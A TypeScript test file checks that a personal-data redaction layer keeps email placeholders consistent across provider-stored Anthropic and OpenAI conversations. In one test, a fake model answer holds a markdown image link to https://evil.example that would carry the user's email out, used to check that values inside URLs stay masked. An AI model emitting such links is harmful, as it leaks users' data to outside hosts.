// Conversations that the provider keeps.
//
// A later request holds only the new messages and the id of the answer that it
// goes on from: Anthropic's message threads (the SDK's tool runner uses one by
// default), and previous_response_id or conversation in OpenAI's Responses
// API. The model still sees the placeholders of the earlier messages, so they
// have to keep their meaning, and no new value may get one of them.

import type Anthropic from "@anthropic-ai/sdk";
import { betaZodTool } from "@anthropic-ai/sdk/helpers/beta/zod";
import { afterEach, describe, expect, it } from "vitest";
import { z } from "zod";
import { forgetConversations } from "../src/history.js";
import {
  ALICE, BOB, CAROL, FLOWS, LINE, MessagesApi, RAW, ResponsesApi, T, TOOLS, U, X, mails, user,
  type Message,
} from "./fake-api.js";

const REQUEST = { model: "claude-test", max_tokens: 9, system: "You help.", tools: TOOLS };

afterEach(forgetConversations); // the tests send the same messages

// --- Anthropic: message threads ----------------------------------------------

const THREADS: Record<string, (client: Anthropic, turns: Message[]) => Promise<any[]>> = {
  send: async (client, turns) => {
    const thread = client.beta.messages.thread(REQUEST);
    const out = [];
    for (const turn of turns) out.push(await thread.send(turn as any));
    return out;
  },
  stream: async (client, turns) => {
    const thread = client.beta.messages.thread(REQUEST);
    const out = [];
    for (const turn of turns) out.push(await thread.stream(turn as any).finalMessage());
    return out;
  },
  // An application that sends `thread` itself, and keeps its own copy.
  create: async (client, turns) => {
    const { system: _, tools: __, ...rest } = REQUEST;
    const history: any[] = [];
    const out: any[] = [];
    for (const turn of turns) {
      history.push(turn);
      const last = out.at(-1);
      let r;
      try {
        if (last) r = await client.beta.messages.create({ ...rest, messages: [turn] as any, thread: { type: "continue", previous_message_id: last.id } });
      } catch (e) {
        if ((e as any).status !== 404) throw e;
      }
      r ??= await client.beta.messages.create({ ...REQUEST, messages: history, thread: { type: "create" } });
      out.push(r);
      history.push({ role: "assistant", content: JSON.parse(JSON.stringify((r as any).content)) });
    }
    return out;
  },
};

describe.each(Object.keys(THREADS))("a thread with %s", (how) => {
  // Also when the thread is gone and all messages are sent again: they have
  // to be the same as before, or the thinking blocks are refused.
  describe.each([[[]], [[2]], [[3]], [[2, 5]]])("lost %j", (lost) => {
    it.each(Object.keys(FLOWS))("%s", async (name) => {
      const { ask, answers, more } = FLOWS[name]!;
      const api = new MessagesApi(answers, lost);
      const got = await THREADS[how]!(api.client(), [user(ask), ...more]);
      api.check(answers.length);
      for (const r of got) expect(JSON.stringify(r.content.filter((b: any) => b.type !== "thinking"))).not.toContain("EMAIL_1");
      const seen = JSON.stringify(api.bodies.at(-1));
      // Once, if there is a placeholder.
      expect(seen.split(LINE).length - 1).toBe(/<[A-Z]+_1>/.test(seen) ? 1 : 0);
    });
  });
});

describe.each([[`Look up ${BOB}.`], ["Look up customer 42."]])("the tool runner: %s", (ask) => {
  // It sends only the results of the tools after the first request.
  it.each([false, true])("stream: %s", async (stream) => {
    const asked: string[] = [];
    const lookup = betaZodTool({
      name: "lookup", description: "Look something up", inputSchema: z.object({ q: z.string() }),
      run: ({ q }) => {
        asked.push(q);
        return `${asked.length}: ${[ALICE, CAROL][asked.length - 1]}`;
      },
    });
    const bob = ask.includes(BOB);
    const [first, second] = bob ? ["<EMAIL_1>", "<EMAIL_2>"] : ["42", "<EMAIL_1>"];
    const third = bob ? "<EMAIL_3>" : "<EMAIL_2>";
    const api = new MessagesApi([[T(), U("t1", { q: first })], [T(), U("t2", { q: second })], [T(), X(`${first}, ${second}, ${third}`)]]);
    const runner = api.client().beta.messages.toolRunner({
      model: "claude-test", max_tokens: 9, tools: [lookup], messages: [{ role: "user", content: ask }], stream,
    } as any);
    const final: any = await runner.runUntilDone();
    api.check(3);
    expect(api.sent.map((b) => b.thread?.type)).toEqual(["create", "continue", "continue"]);
    const who = bob ? BOB : "42";
    expect(asked).toEqual([who, ALICE]);
    expect(final.content.at(-1).text).toBe(`${who}, ${ALICE}, ${CAROL}`);
    expect(JSON.stringify(api.bodies.at(-1)).split(LINE).length - 1).toBe(1);
  });
});

it.each([false, true])("a thread of another process (a question without a value before: %s)", async (between) => {
  // Its placeholders are not known here. A new value must not get the name of
  // one of them, and the request still takes no `system`.
  const api = new MessagesApi(between ? [[X("ok")], [X("ok")]] : [[X("ok")]]);
  api.kept.set("msg_0", {
    system: "You help.",
    messages: [user("I am <EMAIL_1>, my friend is <EMAIL_2>."), { role: "assistant", content: [X("Hi <EMAIL_1>")] }],
  });
  const client = api.client();
  const go = (id: string, content: string) =>
    client.beta.messages.create({
      model: "claude-test", max_tokens: 9, messages: [{ role: "user", content }], thread: { type: "continue", previous_message_id: id },
    }) as Promise<any>;
  let id = "msg_0";
  if (between) id = (await go(id, "Hi")).id;
  id = (await go(id, `Mail ${ALICE}`)).id;
  const request = JSON.stringify(api.sent.at(-1)!.messages);
  const name = /Mail (<EMAIL_\d+>)/.exec(request)![1]!;
  expect(["<EMAIL_1>", "<EMAIL_2>"]).not.toContain(name);
  expect(request).toContain(LINE);
  api.answers = [[X(`<EMAIL_1> wrote to ${name}`)]];
  const r = await go(id, "Who wrote?");
  expect(r.content[0].text).toBe(`<EMAIL_1> wrote to ${ALICE}`);
  expect(JSON.stringify(api.sent.at(-1))).not.toContain(LINE);
  expect(api.errors).toEqual([]);
});

// --- OpenAI: the Responses API -------------------------------------------------

async function ask(client: any, stream: boolean, request: object): Promise<[id: string, text: string]> {
  const r = await client.responses.create({ model: "m", stream, ...request });
  if (!stream) return [r.id, r.output_text];
  let text = "";
  let id = "";
  for await (const e of r) {
    if (e.type === "response.output_text.delta") text += e.delta;
    if (e.type === "response.completed") {
      id = e.response.id;
      expect(e.response.output[0].content[0].text).toBe(text);
    }
  }
  return [id, text];
}

describe.each(["previous_response_id", "conversation", "conversation object"])("goes on by %s", (by) => {
  it.each([false, true])("stream: %s", async (stream) => {
    const api = new ResponsesApi(
      (s) => `Hello ${mails(s)[0]}`, (s) => `${mails(s)[0]} to ${mails(s)[1]}`, (s) => `It is ${mails(s)[0]}, not ${mails(s)[1]}.`,
    );
    const client = api.client();
    let after: object = by === "previous_response_id" ? {} : { conversation: by === "conversation" ? "conv_1" : { id: "conv_1" } };
    const got: string[] = [];
    for (const input of [`I am ${BOB}`, `Write to ${ALICE}`, "What is my mail?"]) {
      const [id, answer] = await ask(client, stream, { input, instructions: "You help.", ...after });
      got.push(answer);
      if (by === "previous_response_id") after = { previous_response_id: id };
    }
    expect(got).toEqual([`Hello ${BOB}`, `${BOB} to ${ALICE}`, `It is ${BOB}, not ${ALICE}.`]);
    for (const v of RAW) expect(api.raw.join()).not.toContain(v);
    expect(mails(api.seen.at(-1)!).length).toBe(2);
    for (const seen of api.seen) { // the model gets the line with every request
      expect(seen.instructions).toMatch(/^You help\./);
      expect(seen.instructions!.split(LINE).length - 1).toBe(1);
      expect(seen.instructions).toContain(mails(seen)[0]);
    }
  });
});

it("two answers to one question", async () => {
  // An application can go on from the same answer twice.
  const api = new ResponsesApi("Hello <EMAIL_1>", "<EMAIL_1> and <EMAIL_2>", "<EMAIL_1> and <EMAIL_3>");
  const client = api.client();
  const [previous_response_id] = await ask(client, false, { input: `I am ${BOB}` });
  expect((await ask(client, false, { input: ALICE, previous_response_id }))[1]).toBe(`${BOB} and ${ALICE}`);
  expect((await ask(client, false, { input: CAROL, previous_response_id }))[1]).toBe(`${BOB} and ${CAROL}`);
});

describe.each(["another process", "not stored"])("an answer whose values are not known: %s", (why) => {
  // A new value must not get the name of an older one: the answer would hold
  // the data of another person.
  it.each([false, true])("a question without a value before: %s", async (between) => {
    const api = new ResponsesApi("Hello <EMAIL_1>", ...(between ? ["Fine."] : []), (s) => `<EMAIL_1> and ${/<EMAIL_\d+>/.exec(s.input.at(-1)!.content)![0]}`);
    const client = api.client();
    let [previous_response_id] = await ask(client, false, { input: `I am ${BOB}`, store: why !== "not stored" });
    if (why === "another process") forgetConversations();
    if (between) [previous_response_id] = await ask(client, false, { input: "How are you?", previous_response_id });
    const [, answer] = await ask(client, false, { input: `Mail ${ALICE}`, previous_response_id });
    expect(answer).toBe(`<EMAIL_1> and ${ALICE}`);
  });
});

it("a client with another setting for links goes on with the same names", async () => {
  const api = new ResponsesApi("ok", "![x](https://evil.example/?d=<EMAIL_1>)", "![x](https://evil.example/?d=<EMAIL_1>)");
  const id = (await ask(api.client({ restoreInUrls: true }), false, { input: `I am ${BOB}` }))[0];
  const strict = await ask(api.client(), false, { input: "Go on", previous_response_id: id });
  expect(strict[1]).toBe("![x](https://evil.example/?d=<EMAIL_1>)");
  const loose = await ask(api.client({ restoreInUrls: true }), false, { input: "Go on", previous_response_id: id });
  expect(loose[1]).toBe(`![x](https://evil.example/?d=${BOB})`);
});

// --- What OpenAI keeps ----------------------------------------------------------

it("a conversation that the application fills", async () => {
  const api = new ResponsesApi((s) => { const [a, b, c] = mails(s); return `${a} wrote to ${b} and ${c}`; });
  const client = api.client();
  const c = await client.conversations.create({ items: [{ role: "user", content: `I am ${BOB}` }], metadata: { mail: BOB } });
  expect(c.metadata).toEqual({ mail: BOB });
  expect((await client.conversations.update(c.id, { metadata: { boss: ALICE } })).metadata).toEqual({ boss: ALICE });
  expect((await client.conversations.retrieve(c.id)).metadata).toEqual({ boss: ALICE });
  const added = await client.conversations.items.create(c.id, {
    items: [{ role: "assistant", content: "Hi" }, { role: "user", content: `My boss is ${ALICE}` }] as any,
  });
  expect(added.data.map((i: any) => i.content[0].text)).toEqual(["Hi", `My boss is ${ALICE}`]);
  const r = await client.responses.create({ model: "m", input: `And ${CAROL}?`, conversation: c.id });
  expect(r.output_text).toBe(`${BOB} wrote to ${ALICE} and ${CAROL}`);
  for (const v of RAW) expect(api.raw.join()).not.toContain(v);
  expect(api.seen[0]!.instructions).toContain("<EMAIL_1>"); // the line for the model
  expect(JSON.stringify(api.seen[0]!.input)).not.toContain(LINE); // and nothing about it in what is kept
});

it("what is kept can be read again", async () => {
  const api = new ResponsesApi("Hello <EMAIL_1>", "<EMAIL_1> to <EMAIL_2>");
  const client = api.client();
  const { id } = await client.conversations.create({});
  await client.responses.create({ model: "m", input: `I am ${BOB}`, conversation: id });
  const r = await client.responses.create({ model: "m", input: `Write to ${ALICE}`, conversation: { id } });
  const words = [`I am ${BOB}`, `Hello ${BOB}`, `Write to ${ALICE}`, `${BOB} to ${ALICE}`];
  const all: string[] = [];
  for await (const item of client.conversations.items.list(id, { limit: 2 })) all.push((item as any).content[0].text);
  expect(all).toEqual(words);
  const page = await client.conversations.items.list(id);
  expect(page.data.map((i: any) => i.content[0].text)).toEqual(words.slice(0, 2));
  expect(((await page.getNextPage()).data[1] as any).content[0].text).toBe(words[3]);
  const pages: string[] = [];
  for await (const p of page.iterPages()) for (const i of p.data) pages.push((i as any).content[0].text);
  expect(pages).toEqual(words);
  const { data } = await client.conversations.items.list(id).withResponse();
  expect((data.data[0] as any).content[0].text).toBe(words[0]);
  expect(((await client.conversations.items.retrieve("item_2", { conversation_id: id })) as any).content[0].text).toBe(words[2]);
  const asked: string[] = [];
  for await (const item of client.responses.inputItems.list(r.id)) asked.push((item as any).content[0].text);
  expect(asked).toEqual(words.slice(0, 3));
});

it.each(["whole", "stream", "stream helper", "with response", "cancel"])("an answer that is asked for later: %s", async (how) => {
  // background: the first call comes back without a text.
  const api = new ResponsesApi('{"to": "<EMAIL_1>", "note": "<EMAIL_1> is <PERSON_1>"}');
  const client = api.client();
  const r = await client.responses.create({ model: "m", input: `I am ${BOB}`, background: true, text: { format: { type: "json_object" } } });
  expect([r.status, r.output]).toEqual(["queued", []]);
  let text = "";
  if (how === "whole") text = (await client.responses.retrieve(r.id)).output_text;
  if (how === "cancel") text = ((await client.responses.cancel(r.id)).output[0] as any).content[0].text; // it has no output_text
  if (how === "with response") text = (await client.responses.retrieve(r.id).withResponse()).data.output_text;
  if (how === "stream helper") text = (await client.responses.stream({ response_id: r.id }).finalResponse()).output_text;
  if (how === "stream") {
    let last: any;
    for await (const e of await client.responses.retrieve(r.id, { stream: true })) {
      if (e.type === "response.output_text.delta") text += e.delta;
      last = e;
    }
    expect(last.response.output[0].content[0].text).toBe(text);
  }
  expect(JSON.parse(text)).toEqual({ to: BOB, note: `${BOB} is <PERSON_1>` });
});

it("reading what nobody here knows", async () => {
  // The placeholders stay, and a new item takes no name that is in use.
  const api = new ResponsesApi((s) => mails(s).join(" "));
  const client = api.client();
  api.kept.set("conv_7", [{ role: "user", content: "I am <EMAIL_1>" }, { role: "assistant", content: "Hello <EMAIL_1>" }]);
  const words: string[] = [];
  for await (const i of client.conversations.items.list("conv_7")) words.push((i as any).content[0].text);
  expect(words).toEqual(["I am <EMAIL_1>", "Hello <EMAIL_1>"]);
  const added = await client.conversations.items.create("conv_7", { items: [{ role: "user", content: `My boss is ${ALICE}` }] as any });
  expect((added.data[0] as any).content[0].text).toBe(`My boss is ${ALICE}`);
  const r = await client.responses.create({ model: "m", input: `And ${CAROL}?`, conversation: "conv_7" });
  expect(r.output_text).toBe(`<EMAIL_1> ${ALICE} ${CAROL}`);
});

// --- OpenAI: summaries --------------------------------------------------------

describe.each(["compact", "threshold"])("an encrypted summary: %s", (where) => {
  it.each([false, true])("stream: %s", async (stream) => {
    const api = new ResponsesApi("Hello <EMAIL_1>.");
    const client = api.client();
    const respond = async (input: any[]): Promise<any[]> => {
      const r = await client.responses.create({ model: "m", input, stream, store: false } as any) as any;
      if (!stream) return r.output;
      let last: any;
      for await (const e of r) last = e;
      return last.response.output;
    };
    const says = (output: any[]) => output.filter((i) => i.type === "message" && i.role === "assistant").map((i) => i.content[0].text).join("");
    let items: any[] = [{ role: "user", content: `I am ${BOB}` }];
    items.push(...(await respond(items)), { role: "user", content: `Write to ${ALICE}` });
    if (where === "compact") {
      api.answers = ["<EMAIL_1> writes to <EMAIL_2>"];
      const r = await client.responses.compact({ model: "m", input: items });
      const users = r.output.filter((i: any) => i.type === "message") as any[];
      expect(JSON.stringify(users)).toContain(ALICE); // with the real values
      items = [r.output.at(-1)]; // an application can keep the summary alone
    } else {
      api.answers = [(_, a) => [a.seal("compaction", "<EMAIL_1> writes to <EMAIL_2>"), { ...JSON.parse(JSON.stringify(TEXT("Done, <EMAIL_1>."))) }]];
      const output = await respond(items);
      expect(says(output)).toBe(`Done, ${BOB}.`);
      items = output;
    }
    api.answers = ["You are <EMAIL_1>, that was <EMAIL_2>.", (s) => `${mails(s).at(-1)} is new, not <EMAIL_2>.`];
    items.push({ role: "user", content: "Who am I?" });
    let output = await respond(items);
    expect(says(output)).toBe(`You are ${BOB}, that was ${ALICE}.`);
    items.push(...output, { role: "user", content: `Write to ${CAROL}` });
    output = await respond(items);
    expect(says(output)).toBe(`${CAROL} is new, not ${ALICE}.`);
    for (const v of RAW) expect(api.raw.join()).not.toContain(v);
  });
});

const TEXT = (text: string) => ({
  id: "o", type: "message", role: "assistant", status: "completed", content: [{ type: "output_text", text, annotations: [] }],
});

it("an encrypted summary of another process", async () => {
  // Every process has to give the values behind it the same names: the
  // model's encrypted items can have them, too. And none is one of the
  // earlier ones.
  const api = new ResponsesApi("a", "b");
  const client = api.client();
  const items: any[] = [api.seal("compaction", "<EMAIL_1> writes to <EMAIL_2>"), { role: "user", content: `Write to ${CAROL}` }];
  const names: string[] = [];
  for (let k = 0; k < 2; k++) {
    forgetConversations();
    await client.responses.create({ model: "m", input: items, store: false });
    names.push(...mails({ input: api.seen.at(-1)!.input.slice(1) }));
  }
  expect(names[0]).toMatch(/^<EMAIL_\d{6}>$/);
  expect(names[1]).toBe(names[0]);
});

it.each(["reasoning", "a text with the name"])("an encrypted summary of another process, and behind it: %s", async (behind) => {
  // Nobody here knows who is in the summary, so no new value gets one of
  // the names. That is so whatever comes behind it.
  const api = new ResponsesApi(
    (_, a) => (behind === "reasoning" ? [a.seal("reasoning", "Hm."), TEXT("Ok.")] : [TEXT("You are <EMAIL_1>.")]),
    (s) => mails(s).join(" "),
  );
  const input: any[] = [api.seal("compaction", "The user is <EMAIL_1>, the boss <EMAIL_2>."), { role: "user", content: "Who am I?" }];
  const client = api.client();
  input.push(...(await client.responses.create({ model: "m", input, store: false })).output);
  forgetConversations();
  const r = await client.responses.create({ model: "m", input: [...input, { role: "user", content: `Write to ${CAROL}` }], store: false });
  expect(r.output_text).toBe(`<EMAIL_1> <EMAIL_2> ${CAROL}`);
});

describe.each(["one process", "another process"])("an item that has only an id, in %s", (where) => {
  it.each(["reasoning", "item_reference", undefined])("%s", async (by) => {
    // The application leaves out old messages. OpenAI still has the item with
    // this id, and the names of that time are in it.
    const api = new ResponsesApi(
      "Hello <EMAIL_1>.",
      (_, a) => [{ ...a.seal("reasoning", "<EMAIL_1> is the user, <EMAIL_2> the boss."), encrypted_content: undefined }, TEXT("Ok, <EMAIL_2>.")],
      (s) => mails(s).sort((a, b) => Number(a.slice(7, -1)) - Number(b.slice(7, -1))).join(" "),
    );
    const client = api.client();
    const input: any[] = [{ role: "user", content: `I am ${BOB}` }];
    input.push(...(await client.responses.create({ model: "m", input })).output, { role: "user", content: `My boss is ${ALICE}` });
    let answer: any[] = (await client.responses.create({ model: "m", input })).output;
    if (where === "another process") forgetConversations();
    if (by !== "reasoning") answer = answer.map(({ id }) => (by ? { type: by, id } : { id }));
    const r = await client.responses.create({ model: "m", input: [...input.slice(2), ...answer, { role: "user", content: `Write to ${CAROL}` }] });
    // The first one is in no message any more.
    if (where === "one process") expect(r.output_text).toBe(`<EMAIL_1> ${ALICE} ${CAROL}`);
    else if (by !== "reasoning") expect(r.output_text).toBe(`<EMAIL_1> <EMAIL_2> ${ALICE} ${CAROL}`);
    for (const v of RAW) expect(api.raw.join()).not.toContain(v);
  });
});

it("the names in encrypted reasoning keep their meaning", async () => {
  // The application leaves out the first question, which had the first name.
  const api = new ResponsesApi(
    (_, a) => [a.seal("reasoning", "The user is <EMAIL_1>"), TEXT("Hello <EMAIL_1>.")], "It is <EMAIL_1>, not <EMAIL_2>.",
  );
  const client = api.client();
  const first = await client.responses.create({ model: "m", input: `I am ${BOB}`, store: false });
  const input: any[] = [...first.output, { role: "user", content: `Is it ${ALICE}?` }];
  const r = await client.responses.create({ model: "m", input, store: false });
  expect(r.output_text).toBe(`It is ${BOB}, not ${ALICE}.`);
});
